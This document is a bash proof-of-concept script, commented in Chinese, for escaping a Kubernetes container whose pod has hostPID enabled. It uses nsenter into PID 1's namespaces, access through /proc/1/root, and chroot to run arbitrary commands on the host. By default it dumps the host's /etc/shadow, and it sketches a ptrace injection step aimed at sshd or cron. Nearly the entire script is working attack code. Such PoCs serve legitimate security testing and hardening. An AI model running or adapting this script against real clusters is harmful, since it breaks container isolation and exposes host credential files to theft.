#!/bin/bash
# =============================================================================
# PoC: hostPID 容器逃逸
# 场景: Pod 配置了 hostPID: true
# 原理: hostPID 允许容器看到宿主机所有进程，通过 nsenter 进入宿主机 namespace
# 风险等级: 严重 (Critical)
# =============================================================================
# 用法: ./hostpid-escape.sh [宿主机命令]

set -euo pipefail

HOST_CMD="${1:-id && cat /etc/shadow}"
PROOF_FILE="/tmp/hostpid-escape-proof"
CLEANUP_DONE=0

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

log_info()  { echo -e "${CYAN}[*]${NC} $1"; }
log_ok()    { echo -e "${GREEN}[+]${NC} $1"; }
log_warn()  { echo -e "${YELLOW}[!]${NC} $1"; }
log_error() { echo -e "${RED}[-]${NC} $1"; }

cleanup() {
    if [[ "$CLEANUP_DONE" -eq 1 ]]; then return; fi
    CLEANUP_DONE=1
}
trap cleanup EXIT INT TERM

# ==================== 检查 hostPID ====================
check_hostpid() {
    log_info "检查 hostPID 是否启用..."

    # 检查是否能看到宿主机进程
    local pid1_comm
    pid1_comm=$(cat /proc/1/comm 2>/dev/null || echo "unknown")
    log_info "PID 1 进程名: $pid1_comm"

    # 容器内 PID 1 通常是自己的 init 进程
    # hostPID 启用时，宿主机进程都可见
    local proc_count
    proc_count=$(ls -d /proc/[0-9]* 2>/dev/null | wc -l || echo "0")
    log_info "可见进程数: $proc_count"

    # 判断是否为宿主机 PID namespace
    if [[ "$pid1_comm" == "systemd" ]] || [[ "$pid1_comm" == "init" ]]; then
        log_ok "PID 1 是宿主机 init 进程 (systemd/init)"
        return 0
    fi

    # 检查 /proc/1/ns/pid
    if [[ -e /proc/1/ns/pid ]]; then
        local container_pid_ns host_pid_ns
        container_pid_ns=$(readlink /proc/self/ns/pid 2>/dev/null || echo "")
        host_pid_ns=$(readlink /proc/1/ns/pid 2>/dev/null || echo "")

        if [[ "$container_pid_ns" == "$host_pid_ns" ]]; then
            log_ok "与宿主机共享 PID namespace"
            return 0
        fi
    fi

    # 通过进程数量判断
    if [[ "$proc_count" -gt 50 ]]; then
        log_ok "进程数量较多 ($proc_count)，可能启用了 hostPID"
        return 0
    fi

    log_warn "无法确认 hostPID 状态，但继续尝试..."
    return 0
}

# ==================== 方法1: nsenter 进入宿主机 ====================
method_nsenter() {
    log_info "方法1: nsenter 进入宿主机 namespace..."

    if ! command -v nsenter &>/dev/null; then
        log_warn "nsenter 不可用"
        # 尝试安装
        if command -v apt-get &>/dev/null; then
            apt-get update -qq && apt-get install -y -qq util-linux 2>/dev/null || true
        elif command -v yum &>/dev/null; then
            yum install -y util-linux 2>/dev/null || true
        fi
    fi

    if ! command -v nsenter &>/dev/null; then
        log_error "nsenter 安装失败"
        return 1
    fi

    # 进入宿主机所有 namespace
    log_info "执行: nsenter -t 1 -m -u -i -n -p -- $HOST_CMD"
    echo ""
    echo "=== 宿主机命令输出 ==="
    nsenter -t 1 -m -u -i -n -p -- sh -c "$HOST_CMD" 2>&1
    echo "======================="
    echo ""

    echo "hostPID + nsenter 逃逸成功" > "$PROOF_FILE"
    return 0
}

# ==================== 方法2: /proc/1/root 直接访问 ====================
method_proc_root() {
    log_info "方法2: 通过 /proc/1/root 访问宿主机文件系统..."

    if [[ ! -d /proc/1/root ]]; then
        log_error "/proc/1/root 不可访问"
        return 1
    fi

    local host_root="/proc/1/root"

    # 检查是否能看到宿主机文件
    if [[ -f "$host_root/etc/shadow" ]]; then
        log_ok "可以直接读取宿主机 /etc/shadow!"
        echo ""
        echo "=== 宿主机 /etc/shadow ==="
        cat "$host_root/etc/shadow" | head -n 5
        echo "==========================="
        echo ""

        # 读取其他敏感文件
        log_info "宿主机 hostname: $(cat "$host_root/etc/hostname" 2>/dev/null || echo 'N/A')"

        echo "hostPID + /proc/1/root 逃逸成功" > "$PROOF_FILE"
        return 0
    fi

    log_warn "/proc/1/root 中未找到宿主机文件"
    return 1
}

# ==================== 方法3: chroot 到宿主机 ====================
method_chroot() {
    log_info "方法3: chroot 到宿主机根文件系统..."

    local host_root="/proc/1/root"

    if [[ ! -d "$host_root" ]]; then
        log_error "宿主机根目录不可访问"
        return 1
    fi

    # 检查 chroot 权限
    if chroot "$host_root" /bin/sh -c "echo test" &>/dev/null; then
        log_ok "chroot 成功!"
        echo ""
        echo "=== chroot 到宿主机后执行命令 ==="
        chroot "$host_root" /bin/sh -c "$HOST_CMD" 2>&1 || true
        echo "==================================="
        echo ""
        echo "hostPID + chroot 逃逸成功" > "$PROOF_FILE"
        return 0
    fi

    log_warn "chroot 失败"
    return 1
}

# ==================== 方法4: ptrace 注入宿主机进程 ====================
method_ptrace() {
    log_info "方法4: ptrace 注入宿主机进程..."

    # 查找宿主机的目标进程
    local target_pid=""
    for pid in /proc/[0-9]*; do
        local pid_num
        pid_num=$(basename "$pid")
        [[ "$pid_num" -eq 1 ]] && continue  # 跳过 init

        local pid_comm
        pid_comm=$(cat "$pid/comm" 2>/dev/null || continue)

        # 寻找宿主机进程（不是容器进程）
        if [[ "$pid_comm" == "sshd" ]] || [[ "$pid_comm" == "cron" ]] || [[ "$pid_comm" == "systemd" ]]; then
            target_pid="$pid_num"
            log_info "找到目标进程: $pid_comm (PID: $target_pid)"
            break
        fi
    done

    if [[ -z "$target_pid" ]]; then
        log_warn "未找到合适的 ptrace 目标进程"
        return 1
    fi

    # 检查 ptrace 是否允许
    local ptrace_scope
    ptrace_scope=$(cat /proc/sys/kernel/yama/ptrace_scope 2>/dev/null || echo "1")

    if [[ "$ptrace_scope" -gt 0 ]]; then
        log_warn "ptrace_scope = $ptrace_scope, 可能限制 ptrace"
    fi

    log_info "ptrace 注入需要交互式操作，跳过自动化"
    return 1
}

# ==================== 主逻辑 ====================
main() {
    echo "============================================="
    echo " hostPID 容器逃逸 PoC"
    echo "============================================="
    echo ""

    check_hostpid

    echo ""
    log_info "尝试逃逸方法..."

    if method_nsenter; then
        log_ok "逃逸成功 (nsenter)"
    elif method_proc_root; then
        log_ok "逃逸成功 (/proc/1/root)"
    elif method_chroot; then
        log_ok "逃逸成功 (chroot)"
    elif method_ptrace; then
        log_ok "逃逸成功 (ptrace)"
    else
        log_error "所有方法均失败"
        log_info "可能需要额外的 capabilities (如 CAP_SYS_ADMIN)"
    fi

    echo ""
    log_info "PoC 执行完毕"
}

main "$@"
